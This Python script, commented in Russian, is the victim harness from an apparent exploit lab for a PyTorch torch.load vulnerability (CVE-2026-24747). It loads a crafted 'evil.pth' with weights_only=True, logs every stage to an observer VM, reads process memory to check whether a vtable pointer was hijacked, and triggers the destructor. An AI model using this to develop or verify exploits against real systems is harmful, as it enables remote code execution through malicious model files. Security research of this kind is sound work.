#!/usr/bin/env python3
"""
CVE-2026-24747 — жертва. Единственное содержательное действие —
torch.load(evil.pth, weights_only=True). Каждый этап логируется на
observer-ВМ ЧЕРЕЗ TCP syslog ДО его выполнения — при смерти процесса
на любом этапе трасса на observer остаётся полной.

КРИТИЧНО (эмпирика этой лаборатории): victim.py НЕ менять между
калибровкой и боем; запуск всегда одинаков, напрямую (tty), без pipe.
"""
import os, struct, sys, subprocess
import torch
import syslog


syslog.openlog(ident="LAB_TARGET_COMPONENT", facility=syslog.LOG_USER)
syslog.syslog(syslog.LOG_INFO, f"START manual load: torch=={torch.__version__}")

EVIL = sys.argv[1] if len(sys.argv) > 1 else "evil.pth"


syslog.syslog(syslog.LOG_INFO, f"stage=start torch={torch.__version__} file={EVIL} pid={os.getpid()}")

syslog.syslog(syslog.LOG_INFO, "stage=load_begin weights_only=True")  # ДО загрузки
obj = torch.load(EVIL, weights_only=True)  # <-- RCE здесь
syslog.syslog(syslog.LOG_INFO, "stage=load_ok")  # дожили — грузилось чисто

# ---- диагностика (те же шаги, каждый — с логом до) ----
M = [
    (
        int(l.split()[0].split("-")[0], 16),
        int(l.split()[0].split("-")[1], 16),
        l.rstrip().split(maxsplit=5)[-1].strip() if len(l.rstrip().split(maxsplit=5)) > 5 else "",
    )
    for l in open("/proc/self/maps")
]


def where(x):
    for a, b, n in M:
        if a <= x < b:
            return n or "anon"
    return "???"


mem = open("/proc/self/mem", "rb", buffering=0)


def rd(a):
    mem.seek(a)
    return struct.unpack("<Q", mem.read(8))[0]


syslog.syslog(syslog.LOG_INFO, "stage=diag_begin")
dp, impl = obj.data_ptr(), obj._cdata
vptr = rd(impl)
sub = (impl - dp) // 8
syslog.syslog(
    syslog.LOG_INFO,
    f"stage=diag dp={dp:#x} impl={impl:#x} SLOT={sub} VT={dp + 0x80:#x} vptr={vptr:#x} "
    f"swapped={'yes' if vptr == dp + 0x80 else 'no'}",
)

syslog.syslog(syslog.LOG_INFO, "stage=del_begin vizual=virtual-dtor-trigger")  # ДО триггера
del obj
syslog.syslog(syslog.LOG_INFO, "stage=del_ok survived=1")

print(f"[report] dp={dp:#x} SLOT={sub} vptr={vptr:#x}")
